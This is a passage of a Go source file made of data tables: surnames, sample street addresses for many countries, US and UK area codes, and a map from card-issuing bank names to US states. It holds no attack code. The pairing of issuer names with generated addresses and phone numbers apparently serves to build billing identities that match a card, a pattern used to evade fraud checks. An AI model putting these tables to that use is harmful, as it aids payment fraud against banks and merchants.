	last:  []string{"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez", "Martinez", "Wilson", "Anderson", "Taylor", "Thomas", "Moore", "Jackson", "Martin", "Lee", "Thompson", "White", "Harris", "Clark", "Lewis", "Robinson", "Walker", "Young", "Allen", "King", "Wright", "Scott", "Hill", "Green", "Adams", "Baker", "Nelson"},
}

var addressPools = map[string][]addrEntry{
	"US": {
		{line1: "1428 Maple Street", city: "Columbus", state: "OH", postal: "43215"},
		{line1: "37 Oakwood Drive", city: "Raleigh", state: "NC", postal: "27601"},
		{line1: "219 Cedar Lane", city: "Portland", state: "OR", postal: "97205"},
		{line1: "4856 Birch Street", city: "Nashville", state: "TN", postal: "37201"},
		{line1: "73 Sunset Boulevard", city: "Austin", state: "TX", postal: "78701"},
		{line1: "912 Elm Street", city: "Memphis", state: "TN", postal: "38103"},
		{line1: "640 Willow Court", city: "Boise", state: "ID", postal: "83702"},
		{line1: "1278 Pinecrest Road", city: "Richmond", state: "VA", postal: "23220"},
		{line1: "342 Aspen Way", city: "Albuquerque", state: "NM", postal: "87102"},
		{line1: "856 Magnolia Avenue", city: "Savannah", state: "GA", postal: "31401"},
		{line1: "210 Hickory Lane", city: "Charleston", state: "SC", postal: "29401"},
		{line1: "4917 Sycamore Street", city: "Indianapolis", state: "IN", postal: "46202"},
		{line1: "630 Lakeside Drive", city: "Madison", state: "WI", postal: "53703"},
		{line1: "1188 Juniper Ridge", city: "Boulder", state: "CO", postal: "80302"},
		{line1: "4790 Redwood Court", city: "Sacramento", state: "CA", postal: "95814"},
		{line1: "256 Cottonwood Pass", city: "Tulsa", state: "OK", postal: "74103"},
		{line1: "834 Dogwood Circle", city: "Birmingham", state: "AL", postal: "35203"},
		{line1: "1290 Spruce Street", city: "Hartford", state: "CT", postal: "06103"},
		{line1: "67 Poplar Avenue", city: "Jacksonville", state: "FL", postal: "32202"},
		{line1: "3712 Chestnut Street", city: "Philadelphia", state: "PA", postal: "19107"},
		{line1: "528 Hickory Ridge", city: "Knoxville", state: "TN", postal: "37902"},
		{line1: "4451 Laurel Canyon Road", city: "Fresno", state: "CA", postal: "93721"},
		{line1: "92 Walnut Street", city: "Worcester", state: "MA", postal: "01608"},
		{line1: "770 Sandhill Road", city: "Mesa", state: "AZ", postal: "85201"},
		{line1: "318 Riverbend Drive", city: "Cincinnati", state: "OH", postal: "45202"},
		{line1: "1460 Glenview Lane", city: "Akron", state: "OH", postal: "44308"},
		{line1: "613 Forest Hills Boulevard", city: "Buffalo", state: "NY", postal: "14202"},
		{line1: "822 Meadowbrook Avenue", city: "Lincoln", state: "NE", postal: "68508"},
		{line1: "459 Orchard Lane", city: "Spokane", state: "WA", postal: "99201"},
		{line1: "117 Bridle Path", city: "Stamford", state: "CT", postal: "06901"},
	},
	"CA": {
		{line1: "88 Bloor Street West", city: "Toronto", state: "ON", postal: "M5S 1M8"},
		{line1: "412 Queen Street East", city: "Toronto", state: "ON", postal: "M5A 1T3"},
		{line1: "156 Yonge Street", city: "Toronto", state: "ON", postal: "M5B 1E8"},
		{line1: "790 Hastings Street", city: "Vancouver", state: "BC", postal: "V6B 1M9"},
		{line1: "235 Commercial Drive", city: "Vancouver", state: "BC", postal: "V5L 3W5"},
		{line1: "88 Whyte Avenue", city: "Edmonton", state: "AB", postal: "T6E 2M7"},
		{line1: "410 17th Avenue SW", city: "Calgary", state: "AB", postal: "T2S 0B5"},
		{line1: "203 Bank Street", city: "Ottawa", state: "ON", postal: "K2P 1Y3"},
		{line1: "675 rue Saint-Jacques", city: "Montreal", state: "QC", postal: "H3C 1G1"},
		{line1: "440 rue Sherbrooke Est", city: "Montreal", state: "QC", postal: "H2L 1H1"},
		{line1: "1280 rue Saint-Denis", city: "Montreal", state: "QC", postal: "H2X 3J7"},
		{line1: "52 King Street North", city: "Waterloo", state: "ON", postal: "N2J 2W6"},
	},
	"GB": {
		{line1: "14 High Street", city: "Bath", state: "England", postal: "BA1 2AJ"},
		{line1: "78 Castle Street", city: "Edinburgh", state: "Scotland", postal: "EH2 3DN"},
		{line1: "23 George Street", city: "Liverpool", state: "England", postal: "L1 8JQ"},
		{line1: "91 Corporation Road", city: "Cardiff", state: "Wales", postal: "CF11 7AR"},
		{line1: "36 Westgate Road", city: "Newcastle", state: "England", postal: "NE4 5QG"},
		{line1: "158 Western Road", city: "Leicester", state: "England", postal: "LE3 0QZ"},
		{line1: "42 Bridge Street", city: "Chester", state: "England", postal: "CH1 1NW"},
		{line1: "67 London Road", city: "Sheffield", state: "England", postal: "S2 4LW"},
		{line1: "119 Kingsway", city: "London", state: "England", postal: "WC2B 6DU"},
		{line1: "8 Mill Street", city: "Norwich", state: "England", postal: "NR2 1DX"},
		{line1: "34 New Street", city: "Exeter", state: "England", postal: "EX4 3HW"},
		{line1: "112 Fore Street", city: "Taunton", state: "England", postal: "TA1 1HX"},
	},
	"IN": {
		{line1: "12 Ring Road", city: "New Delhi", state: "DL", postal: "110001"},
		{line1: "45 Marine Drive", city: "Mumbai", state: "MH", postal: "400020"},
		{line1: "8 Brigade Road", city: "Bangalore", state: "KA", postal: "560025"},
		{line1: "23 Cathedral Road", city: "Chennai", state: "TN", postal: "600086"},
		{line1: "67 Park Street", city: "Kolkata", state: "WB", postal: "700016"},
		{line1: "34 MG Road", city: "Pune", state: "MH", postal: "411001"},
		{line1: "91 Banjara Hills Road", city: "Hyderabad", state: "TS", postal: "500034"},
		{line1: "18 Marine Beach Road", city: "Visakhapatnam", state: "AP", postal: "530002"},
		{line1: "52 Residency Road", city: "Jaipur", state: "RJ", postal: "302001"},
		{line1: "7 Hazratganj", city: "Lucknow", state: "UP", postal: "226001"},
	},
	"DE": {
		{line1: "Schönhauser Allee 42", city: "Berlin", state: "BE", postal: "10437"},
		{line1: "Kastanienallee 67", city: "Berlin", state: "BE", postal: "10119"},
		{line1: "Maximilianstraße 28", city: "Munich", state: "BY", postal: "80539"},
		{line1: "Schillerstraße 14", city: "Munich", state: "BY", postal: "80336"},
		{line1: "Zeil 106", city: "Frankfurt", state: "HE", postal: "60313"},
		{line1: "Berger Straße 89", city: "Frankfurt", state: "HE", postal: "60385"},
		{line1: "Mönckebergstraße 7", city: "Hamburg", state: "HH", postal: "20095"},
		{line1: "Altonaer Straße 45", city: "Hamburg", state: "HH", postal: "20355"},
		{line1: "Königstraße 48", city: "Stuttgart", state: "BW", postal: "70173"},
		{line1: "Hohenzollernstraße 12", city: "Cologne", state: "NW", postal: "50674"},
	},
	"FR": {
		{line1: "12 Rue de Rivoli", city: "Paris", state: "IDF", postal: "75004"},
		{line1: "88 Rue du Faubourg", city: "Paris", state: "IDF", postal: "75008"},
		{line1: "34 Rue de la République", city: "Lyon", state: "ARA", postal: "69002"},
		{line1: "15 Cours Mirabeau", city: "Marseille", state: "PAC", postal: "13100"},
		{line1: "67 Rue Sainte-Catherine", city: "Bordeaux", state: "NAQ", postal: "33000"},
		{line1: "23 Place Bellecour", city: "Lyon", state: "ARA", postal: "69002"},
		{line1: "41 Rue Gambetta", city: "Toulouse", state: "OCC", postal: "31000"},
		{line1: "8 Rue de la Paix", city: "Nantes", state: "PDL", postal: "44000"},
		{line1: "52 Avenue Jean Médecin", city: "Nice", state: "PAC", postal: "06000"},
		{line1: "19 Rue Serpenoise", city: "Metz", state: "GES", postal: "57000"},
	},
	"AU": {
		{line1: "88 Pitt Street", city: "Sydney", state: "NSW", postal: "2000"},
		{line1: "412 George Street", city: "Sydney", state: "NSW", postal: "2000"},
		{line1: "67 Queen Street", city: "Melbourne", state: "VIC", postal: "3000"},
		{line1: "230 Collins Street", city: "Melbourne", state: "VIC", postal: "3000"},
		{line1: "91 Adelaide Street", city: "Brisbane", state: "QLD", postal: "4000"},
		{line1: "34 Murray Street", city: "Perth", state: "WA", postal: "6000"},
		{line1: "12 Rundle Mall", city: "Adelaide", state: "SA", postal: "5000"},
		{line1: "78 Macquarie Street", city: "Hobart", state: "TAS", postal: "7000"},
		{line1: "45 Civic Square", city: "Canberra", state: "ACT", postal: "2600"},
		{line1: "23 Smith Street", city: "Darwin", state: "NT", postal: "0800"},
	},
	"BR": {
		{line1: "Rua Oscar Freire 1200", city: "Sao Paulo", state: "SP", postal: "01426-001"},
		{line1: "Rua Augusta 2300", city: "Sao Paulo", state: "SP", postal: "01312-100"},
		{line1: "Av Paulista 1578", city: "Sao Paulo", state: "SP", postal: "01310-200"},
		{line1: "Rua das Flores 78", city: "Rio de Janeiro", state: "RJ", postal: "20021-090"},
		{line1: "Av Atlantica 1702", city: "Rio de Janeiro", state: "RJ", postal: "22021-001"},
		{line1: "Rua Sete de Setembro 45", city: "Belo Horizonte", state: "MG", postal: "30130-150"},
		{line1: "Rua XV de Novembro 231", city: "Curitiba", state: "PR", postal: "80060-000"},
		{line1: "Rua Bom Jesus 120", city: "Porto Alegre", state: "RS", postal: "90035-020"},
	},
	"MX": {
		{line1: "Av Reforma 222", city: "Mexico City", state: "CDMX", postal: "06600"},
		{line1: "Calle Madero 28", city: "Mexico City", state: "CDMX", postal: "06000"},
		{line1: "Av Insurgentes Sur 1234", city: "Mexico City", state: "CDMX", postal: "03200"},
		{line1: "Av Vallarta 3300", city: "Guadalajara", state: "JAL", postal: "44690"},
		{line1: "Calle Morelos 45", city: "Guadalajara", state: "JAL", postal: "44100"},
		{line1: "Calle 60 No 344", city: "Merida", state: "YUC", postal: "97000"},
		{line1: "Av Universidad 88", city: "Monterrey", state: "NL", postal: "64610"},
		{line1: "Calle Zaragoza 120", city: "Puebla", state: "PUE", postal: "72000"},
	},
	"JP": {
		{line1: "1-2-3 Jingumae", city: "Tokyo", state: "Tokyo", postal: "150-0001"},
		{line1: "4-5-6 Hiroo", city: "Tokyo", state: "Tokyo", postal: "150-0012"},
		{line1: "2-1-3 Marunouchi", city: "Tokyo", state: "Tokyo", postal: "100-0005"},
		{line1: "3-12-6 Roppongi", city: "Tokyo", state: "Tokyo", postal: "106-0032"},
		{line1: "1-8-8 Dojima", city: "Osaka", state: "Osaka", postal: "530-0003"},
		{line1: "3-4-5 Nakanoshima", city: "Osaka", state: "Osaka", postal: "530-0005"},
		{line1: "4-6-20 Sakae", city: "Nagoya", state: "Aichi", postal: "460-0008"},
		{line1: "2-3-1 Tenjin", city: "Fukuoka", state: "Fukuoka", postal: "812-0011"},
	},
	"KR": {
		{line1: "123 Sejong-daero", city: "Seoul", state: "Seoul", postal: "04524"},
		{line1: "456 Gangnam-daero", city: "Seoul", state: "Seoul", postal: "06160"},
		{line1: "789 Teheran-ro", city: "Seoul", state: "Seoul", postal: "06132"},
		{line1: "321 Haeundae-gu", city: "Busan", state: "Busan", postal: "48058"},
		{line1: "654 Seomyeon-ro", city: "Busan", state: "Busan", postal: "47294"},
		{line1: "78 Dongseong-ro", city: "Daegu", state: "Daegu", postal: "41911"},
	},
	"SG": {
		{line1: "88 Orchard Road", city: "Singapore", state: "Singapore", postal: "238826"},
		{line1: "45 Tanglin Road", city: "Singapore", state: "Singapore", postal: "247904"},
		{line1: "12 Marina Boulevard", city: "Singapore", state: "Singapore", postal: "018982"},
		{line1: "67 Somerset Road", city: "Singapore", state: "Singapore", postal: "238163"},
		{line1: "34 Cantonment Road", city: "Singapore", state: "Singapore", postal: "089751"},
		{line1: "89 East Coast Road", city: "Singapore", state: "Singapore", postal: "428752"},
	},
	"AE": {
		{line1: "Sheikh Zayed Road 340", city: "Dubai", state: "Dubai", postal: "00000"},
		{line1: "Al Wasl Road 78", city: "Dubai", state: "Dubai", postal: "00000"},
		{line1: "Khalifa Street 120", city: "Abu Dhabi", state: "Abu Dhabi", postal: "00000"},
		{line1: "Hamdan Street 45", city: "Abu Dhabi", state: "Abu Dhabi", postal: "00000"},
		{line1: "Corniche Road 200", city: "Abu Dhabi", state: "Abu Dhabi", postal: "00000"},
	},
	"NL": {
		{line1: "Kalverstraat 78", city: "Amsterdam", state: "NH", postal: "1012 PH"},
		{line1: "Prinsengracht 240", city: "Amsterdam", state: "NH", postal: "1016 GV"},
		{line1: "Herengracht 120", city: "Amsterdam", state: "NH", postal: "1015 BG"},
		{line1: "Lijnbaan 45", city: "Rotterdam", state: "ZH", postal: "3012 EA"},
		{line1: "Witte de Withstraat 12", city: "Rotterdam", state: "ZH", postal: "3012 BS"},
		{line1: "Vismarkt 8", city: "Utrecht", state: "UT", postal: "3511 LK"},
		{line1: "Steenstraat 34", city: "Eindhoven", state: "NB", postal: "5611 DK"},
	},
	"IT": {
		{line1: "Via del Corso 320", city: "Rome", state: "RM", postal: "00186"},
		{line1: "Via Nazionale 230", city: "Rome", state: "RM", postal: "00184"},
		{line1: "Via Montenapoleone 8", city: "Milan", state: "MI", postal: "20121"},
		{line1: "Corso Buenos Aires 45", city: "Milan", state: "MI", postal: "20124"},
		{line1: "Via Garibaldi 12", city: "Turin", state: "TO", postal: "10122"},
		{line1: "Via Toledo 56", city: "Naples", state: "NA", postal: "80134"},
		{line1: "Via de Tornabuoni 8", city: "Florence", state: "FI", postal: "50123"},
	},
	"ES": {
		{line1: "Gran Via 32", city: "Madrid", state: "Madrid", postal: "28013"},
		{line1: "Calle de Alcala 78", city: "Madrid", state: "Madrid", postal: "28009"},
		{line1: "Calle de Preciados 23", city: "Madrid", state: "Madrid", postal: "28013"},
		{line1: "Passeig de Gracia 43", city: "Barcelona", state: "Barcelona", postal: "08007"},
		{line1: "Calle de Serrano 45", city: "Madrid", state: "Madrid", postal: "28001"},
		{line1: "La Rambla 88", city: "Barcelona", state: "Barcelona", postal: "08002"},
		{line1: "Calle de Jorge Juan 12", city: "Valencia", state: "Valencia", postal: "46006"},
	},
	"TR": {
		{line1: "Istiklal Caddesi No 120", city: "Istanbul", state: "Istanbul", postal: "34430"},
		{line1: "Bagdat Caddesi 200", city: "Istanbul", state: "Istanbul", postal: "34740"},
		{line1: "Halaskargazi Mah 45", city: "Istanbul", state: "Istanbul", postal: "34371"},
		{line1: "Ataturk Bulvari 50", city: "Ankara", state: "Ankara", postal: "06100"},
		{line1: "Tunali Hilmi Caddesi 78", city: "Ankara", state: "Ankara", postal: "06680"},
		{line1: "Kordon Boyu 12", city: "Izmir", state: "Izmir", postal: "35260"},
	},
	"ZA": {
		{line1: "42 Jan Smuts Avenue", city: "Johannesburg", state: "GP", postal: "2196"},
		{line1: "78 Rivonia Road", city: "Sandton", state: "GP", postal: "2196"},
		{line1: "120 Bree Street", city: "Cape Town", state: "WC", postal: "8001"},
		{line1: "34 Long Street", city: "Cape Town", state: "WC", postal: "8001"},
		{line1: "67 Florida Road", city: "Durban", state: "KZN", postal: "4001"},
		{line1: "23 Church Street", city: "Pretoria", state: "GP", postal: "0002"},
	},
	"PL": {
		{line1: "ulica Nowy Swiat 35", city: "Warsaw", state: "Masovia", postal: "00-029"},
		{line1: "ulica Marszalkowska 89", city: "Warsaw", state: "Masovia", postal: "00-688"},
		{line1: "Rynek Glowny 12", city: "Krakow", state: "Lesser Poland", postal: "31-042"},
		{line1: "ulica Florianska 23", city: "Krakow", state: "Lesser Poland", postal: "31-019"},
		{line1: "ulica Piotrkowska 78", city: "Lodz", state: "Lodz", postal: "90-001"},
		{line1: "ulica Dluga 45", city: "Gdansk", state: "Pomerania", postal: "80-001"},
	},
	"SE": {
		{line1: "Drottninggatan 53", city: "Stockholm", state: "Stockholm", postal: "111 21"},
		{line1: "Kungsgatan 32", city: "Stockholm", state: "Stockholm", postal: "111 56"},
		{line1: "Vasagatan 18", city: "Stockholm", state: "Stockholm", postal: "111 20"},
		{line1: "Avenyn 12", city: "Gothenburg", state: "Vastra Gotaland", postal: "411 36"},
		{line1: "Storgatan 45", city: "Malmo", state: "Skane", postal: "211 21"},
	},
	"CH": {
		{line1: "Bahnhofstrasse 1", city: "Zurich", state: "ZH", postal: "8001"},
		{line1: "Niederdorfstrasse 12", city: "Zurich", state: "ZH", postal: "8001"},
		{line1: "Rue du Rhone 8", city: "Geneva", state: "GE", postal: "1204"},
		{line1: "Rue de Lausanne 45", city: "Geneva", state: "GE", postal: "1202"},
		{line1: "Kramgasse 23", city: "Bern", state: "BE", postal: "3011"},
		{line1: "Marktgasse 8", city: "Bern", state: "BE", postal: "3011"},
	},
	"PH": {
		{line1: "Ayala Avenue 6788", city: "Makati", state: "Metro Manila", postal: "1226"},
		{line1: "Ortigas Center 88", city: "Pasig", state: "Metro Manila", postal: "1605"},
		{line1: "Roxas Boulevard 1200", city: "Manila", state: "Metro Manila", postal: "1000"},
		{line1: "Session Road 45", city: "Baguio", state: "Benguet", postal: "2600"},
		{line1: "Jones Avenue 23", city: "Cebu City", state: "Cebu", postal: "6000"},
	},
	"NG": {
		{line1: "25 Marina Street", city: "Lagos", state: "Lagos", postal: "101001"},
		{line1: "78 Adeola Odeku Street", city: "Lagos", state: "Lagos", postal: "101001"},
		{line1: "34 Wuse 2 Market Road", city: "Abuja", state: "FCT", postal: "900101"},
		{line1: "12 Aba Road", city: "Port Harcourt", state: "Rivers", postal: "500001"},
	},
	"ID": {
		{line1: "Jl Sudirman 88", city: "Jakarta", state: "DKI Jakarta", postal: "12190"},
		{line1: "Jl Thamrin 45", city: "Jakarta", state: "DKI Jakarta", postal: "10350"},
		{line1: "Jl Diponegoro 78", city: "Bandung", state: "Jawa Barat", postal: "40115"},
		{line1: "Jl Pemuda 120", city: "Surabaya", state: "Jawa Timur", postal: "60275"},
	},
	"TH": {
		{line1: "88 Silom Road", city: "Bangkok", state: "Bangkok", postal: "10500"},
		{line1: "45 Sukhumvit Road", city: "Bangkok", state: "Bangkok", postal: "10110"},
		{line1: "120 Nimmanahaeminda", city: "Chiang Mai", state: "Chiang Mai", postal: "50200"},
		{line1: "67 Pattaya Beach Road", city: "Pattaya", state: "Chonburi", postal: "20150"},
	},
	"VN": {
		{line1: "88 Nguyen Hue Street", city: "Ho Chi Minh City", state: "Ho Chi Minh", postal: "700010"},
		{line1: "45 Le Loi Street", city: "Ho Chi Minh City", state: "Ho Chi Minh", postal: "700010"},
		{line1: "120 Ba Trieu Street", city: "Hanoi", state: "Hanoi", postal: "100000"},
		{line1: "67 Tran Phu Street", city: "Da Nang", state: "Da Nang", postal: "550000"},
	},
	"IE": {
		{line1: "45 Grafton Street", city: "Dublin", state: "Leinster", postal: "D02"},
		{line1: "88 Henry Street", city: "Dublin", state: "Leinster", postal: "D01"},
		{line1: "23 Patrick Street", city: "Cork", state: "Munster", postal: "T12"},
		{line1: "67 Eyre Square", city: "Galway", state: "Connacht", postal: "H91"},
	},
	"NZ": {
		{line1: "88 Queen Street", city: "Auckland", state: "Auckland", postal: "1010"},
		{line1: "45 Lambton Quay", city: "Wellington", state: "Wellington", postal: "6011"},
		{line1: "120 Cashel Street", city: "Christchurch", state: "Canterbury", postal: "8011"},
	},
	"PT": {
		{line1: "Rua Augusta 88", city: "Lisbon", state: "Lisboa", postal: "1100-053"},
		{line1: "Av da Liberdade 45", city: "Lisbon", state: "Lisboa", postal: "1250-138"},
		{line1: "Rua Santa Catarina 120", city: "Porto", state: "Porto", postal: "4000-441"},
	},
	"AT": {
		{line1: "Kartnerstrasse 23", city: "Vienna", state: "Vienna", postal: "1010"},
		{line1: "Mariahilfer Strasse 78", city: "Vienna", state: "Vienna", postal: "1070"},
		{line1: "Getreidegasse 45", city: "Salzburg", state: "Salzburg", postal: "5020"},
	},
	"BE": {
		{line1: "Rue Neuve 45", city: "Brussels", state: "Brussels", postal: "1000"},
		{line1: "Meir 78", city: "Antwerp", state: "Antwerp", postal: "2000"},
		{line1: "Veldstraat 34", city: "Ghent", state: "East Flanders", postal: "9000"},
	},
	"NO": {
		{line1: "Karl Johans gate 45", city: "Oslo", state: "Oslo", postal: "0162"},
		{line1: "Bogstadveien 23", city: "Oslo", state: "Oslo", postal: "0355"},
		{line1: "Nordre gate 12", city: "Trondheim", state: "Trondelag", postal: "7011"},
	},
	"DK": {
		{line1: "Stroget 23", city: "Copenhagen", state: "Capital Region", postal: "1162"},
		{line1: "Kobmagergade 45", city: "Copenhagen", state: "Capital Region", postal: "1150"},
		{line1: "Jernbanegade 12", city: "Aarhus", state: "Central Jutland", postal: "8000"},
	},
	"FI": {
		{line1: "Aleksanterinkatu 45", city: "Helsinki", state: "Uusimaa", postal: "00100"},
		{line1: "Mannerheimintie 78", city: "Helsinki", state: "Uusimaa", postal: "00260"},
		{line1: "Hameenkatu 12", city: "Tampere", state: "Pirkanmaa", postal: "33100"},
	},
	"CZ": {
		{line1: "Vaclavske namesti 23", city: "Prague", state: "Prague", postal: "110 00"},
		{line1: "Na Prikope 14", city: "Prague", state: "Prague", postal: "110 00"},
		{line1: "Masarykovo namesti 45", city: "Brno", state: "South Moravia", postal: "602 00"},
	},
	"GR": {
		{line1: "Ermou Street 45", city: "Athens", state: "Attica", postal: "10557"},
		{line1: "Stadiou Street 78", city: "Athens", state: "Attica", postal: "10564"},
		{line1: "Tsimiski Street 23", city: "Thessaloniki", state: "Central Macedonia", postal: "54624"},
	},
	"HU": {
		{line1: "Vaci utca 45", city: "Budapest", state: "Budapest", postal: "1051"},
		{line1: "Andrassy ut 78", city: "Budapest", state: "Budapest", postal: "1062"},
		{line1: "Rakoczi ut 23", city: "Budapest", state: "Budapest", postal: "1072"},
	},
	"RO": {
		{line1: "Calea Victoriei 45", city: "Bucharest", state: "Bucharest", postal: "010081"},
		{line1: "Bulevardul Magheru 78", city: "Bucharest", state: "Bucharest", postal: "010162"},
		{line1: "Strada Lipscani 23", city: "Bucharest", state: "Bucharest", postal: "030023"},
	},
	"AR": {
		{line1: "Av Santa Fe 1234", city: "Buenos Aires", state: "CABA", postal: "C1060AAZ"},
		{line1: "Calle Florida 45", city: "Buenos Aires", state: "CABA", postal: "C1005AAJ"},
		{line1: "Av Corrientes 1200", city: "Buenos Aires", state: "CABA", postal: "C1043AAZ"},
		{line1: "Av 9 de Julio 78", city: "Cordoba", state: "Cordoba", postal: "X5000"},
	},
	"CL": {
		{line1: "Av Providencia 1200", city: "Santiago", state: "Santiago", postal: "7500000"},
		{line1: "Calle Huérfanos 789", city: "Santiago", state: "Santiago", postal: "8320000"},
		{line1: "Av Apoquindo 4500", city: "Santiago", state: "Santiago", postal: "8320000"},
	},
	"CO": {
		{line1: "Calle 85 No 12-34", city: "Bogota", state: "Bogota", postal: "110221"},
		{line1: "Av El Dorado 78", city: "Bogota", state: "Bogota", postal: "110111"},
		{line1: "Calle 70 No 45-67", city: "Medellin", state: "Antioquia", postal: "050010"},
	},
	"PE": {
		{line1: "Av Javier Prado 1200", city: "Lima", state: "Lima", postal: "15046"},
		{line1: "Calle de la Unión 45", city: "Lima", state: "Lima", postal: "15001"},
		{line1: "Av Arequipa 2300", city: "Lima", state: "Lima", postal: "15073"},
	},
	"EG": {
		{line1: "Tahrir Square 12", city: "Cairo", state: "Cairo", postal: "11511"},
		{line1: "Nile Corniche 78", city: "Cairo", state: "Cairo", postal: "11519"},
		{line1: "Port Said Street 45", city: "Alexandria", state: "Alexandria", postal: "21599"},
	},
	"MA": {
		{line1: "Avenue Mohammed V 78", city: "Casablanca", state: "Casablanca", postal: "20000"},
		{line1: "Rue de la Liberté 45", city: "Casablanca", state: "Casablanca", postal: "20000"},
		{line1: "Avenue des FAR 12", city: "Rabat", state: "Rabat", postal: "10000"},
	},
	"PK": {
		{line1: "Main Boulevard 45", city: "Lahore", state: "Punjab", postal: "54000"},
		{line1: "Shahrah-e-Faisal 120", city: "Karachi", state: "Sindh", postal: "75350"},
		{line1: "Blue Area 78", city: "Islamabad", state: "Islamabad", postal: "44000"},
	},
	"BD": {
		{line1: "Gulshan Avenue 45", city: "Dhaka", state: "Dhaka", postal: "1212"},
		{line1: "Banani Road 12", city: "Dhaka", state: "Dhaka", postal: "1213"},
		{line1: "Agrabad Commercial 78", city: "Chittagong", state: "Chittagong", postal: "4100"},
	},
	"HK": {
		{line1: "88 Queens Road Central", city: "Hong Kong", state: "Hong Kong Island", postal: "000000"},
		{line1: "45 Nathan Road", city: "Kowloon", state: "Kowloon", postal: "000000"},
		{line1: "12 Canton Road", city: "Kowloon", state: "Kowloon", postal: "000000"},
	},
	"RU": {
		{line1: "Tverskaya ulitsa 45", city: "Moscow", state: "Moscow", postal: "125009"},
		{line1: "ulitsa Arbat 12", city: "Moscow", state: "Moscow", postal: "119019"},
		{line1: "Nevsky prospekt 78", city: "St Petersburg", state: "St Petersburg", postal: "191025"},
	},
	"UA": {
		{line1: "vulitsya Khreshchatyk 23", city: "Kyiv", state: "Kyiv", postal: "01001"},
		{line1: "vulitsya Derzhavynska 45", city: "Lviv", state: "Lviv", postal: "79000"},
	},
	"SA": {
		{line1: "King Fahd Road 78", city: "Riyadh", state: "Riyadh", postal: "11564"},
		{line1: "Olaya Street 120", city: "Riyadh", state: "Riyadh", postal: "12211"},
		{line1: "Tahlia Street 45", city: "Jeddah", state: "Makkah", postal: "21413"},
	},
	"IL": {
		{line1: "Dizengoff Street 78", city: "Tel Aviv", state: "Tel Aviv", postal: "6433202"},
		{line1: "Rothschild Boulevard 45", city: "Tel Aviv", state: "Tel Aviv", postal: "6688213"},
		{line1: "Jaffa Road 120", city: "Jerusalem", state: "Jerusalem", postal: "9431001"},
	},
	"KE": {
		{line1: "MoA Avenue 45", city: "Nairobi", state: "Nairobi", postal: "00100"},
		{line1: "Kenyatta Avenue 78", city: "Nairobi", state: "Nairobi", postal: "00100"},
		{line1: "Tom Mboya Street 23", city: "Nairobi", state: "Nairobi", postal: "00100"},
	},
}

var fallbackAddress = addrEntry{line1: "1428 Maple Street", city: "Columbus", state: "OH", postal: "43215"}

var usAreaCodes = map[string][]string{
	"NY": {"212", "315", "347", "516", "518", "585", "607", "631", "646", "716", "718", "845", "914", "917", "929", "934"},
	"NC": {"252", "336", "704", "743", "828", "910", "919", "980", "984"},
	"CA": {"209", "213", "310", "323", "341", "408", "415", "424", "442", "510", "530", "559", "562", "619", "626", "628", "650", "657", "661", "669", "707", "714", "747", "760", "805", "818", "820", "831", "858", "909", "916", "925", "949", "951"},
	"VA": {"276", "434", "540", "571", "703", "757", "804"},
	"CT": {"203", "475", "860", "959"},
	"PA": {"215", "223", "267", "272", "412", "445", "484", "570", "610", "717", "724", "814", "878"},
	"OH": {"216", "220", "234", "326", "330", "380", "419", "440", "513", "567", "614", "740", "937"},
	"DE": {"302"},
	"MN": {"218", "320", "507", "563", "612", "651", "763", "952"},
	"MI": {"231", "248", "269", "313", "517", "586", "616", "734", "810", "906", "947", "989"},
	"TX": {"210", "214", "254", "281", "325", "346", "361", "409", "432", "469", "512", "682", "713", "726", "737", "806", "817", "830", "832", "903", "915", "936", "940", "956", "972", "979"},
	"SD": {"605"},
	"NV": {"702", "725"},
	"UT": {"385", "435", "801"},
	"IL": {"217", "224", "309", "312", "331", "618", "630", "708", "773", "779", "815", "847", "872"},
	"IN": {"219", "260", "317", "463", "574", "765", "812", "930"},
	"FL": {"239", "305", "321", "352", "386", "407", "561", "689", "727", "754", "772", "786", "813", "850", "863", "904", "954"},
	"AL": {"205", "251", "256", "334", "938"},
	"GA": {"229", "404", "470", "478", "678", "706", "762", "770", "912"},
	"TN": {"423", "615", "629", "731", "865", "901", "931"},
	"OR": {"458", "503", "541", "971"},
	"ID": {"208", "986"},
	"NM": {"505", "575"},
	"SC": {"803", "843", "854"},
	"WA": {"206", "253", "360", "425", "509", "564"},
	"MA": {"617", "857", "508", "774", "978", "351"},
	"AZ": {"480", "520", "602", "623", "928"},
	"CO": {"303", "720", "719", "970"},
	"MO": {"314", "417", "573", "636", "660", "816"},
	"WI": {"262", "414", "534", "608", "715", "920"},
	"OK": {"405", "539", "580", "918"},
	"KY": {"270", "364", "502", "606", "859"},
	"LA": {"225", "318", "337", "504", "985"},
	"MD": {"240", "301", "410", "443", "667"},
	"NJ": {"201", "609", "732", "848", "856", "862", "908", "973"},
	"MS": {"601", "769"},
	"NE": {"402", "531"},
	"IA": {"319", "515", "563", "712"},
	"KS": {"316", "620", "785", "913"},
	"AR": {"479", "501", "870"},
	"HI": {"808"},
	"AK": {"907"},
	"MT": {"406"},
	"WY": {"307"},
	"ND": {"701"},
	"VT": {"802"},
	"NH": {"603"},
	"ME": {"207"},
	"RI": {"401"},
	"WV": {"304", "681"},
	"DC": {"202"},
}

var ukAreaCodes = map[string][]string{
	"England":  {"20", "121", "161", "113", "114", "115", "116", "117", "118", "1392", "1394", "1604", "1706", "1733", "1794", "1865", "1904", "2380", "2920", "3310", "4232", "2392", "2380"},
	"Scotland": {"141", "131", "1224", "1382", "141", "1501", "1656", "1690"},
	"Wales":    {"2920", "2921", "2922", "2923", "2924", "2925", "2926", "1248", "1452", "1554", "1639", "1656", "1709", "1782", "1792"},
}

var bankStateMap = map[string]string{
	"chase":              "NY",
	"jpmorgan":           "NY",
	"j.p.":               "NY",
	"bank of america":    "NC",
	"bofa":               "NC",
	"wells fargo":        "CA",
	"wells":              "CA",
	"citi":               "NY",
	"citibank":           "NY",
	"citizens":           "NY",
	"capital one":        "VA",
	"capitalone":         "VA",
	"discover":           "DE",
	"discover bank":      "DE",
	"american express":   "UT",
	"amex":               "UT",
	"synchrony":          "CT",
	"synchrony bank":     "CT",
	"us bank":            "MN",
	"u.s. bank":          "MN",
	"pnc":                "PA",
	"pnc bank":           "PA",
	"truist":             "NC",
	"truist bank":        "NC",
	"fifth third":        "OH",
	"fifth third bank":   "OH",
	"keybank":            "OH",
	"key":                "OH",
	"regions":            "AL",
	"regions bank":       "AL",
	"bbva":               "TX",
	"bbva usa":           "TX",
	"compass":            "TX",
	"compass bank":       "TX",
	"merrick":            "TX",
	"merrick bank":       "TX",
	"credit one":         "NV",
	"credit one bank":    "NV",
	"barclays":           "DE",
	"barclaycard":        "DE",
	"hsbc":               "DE",
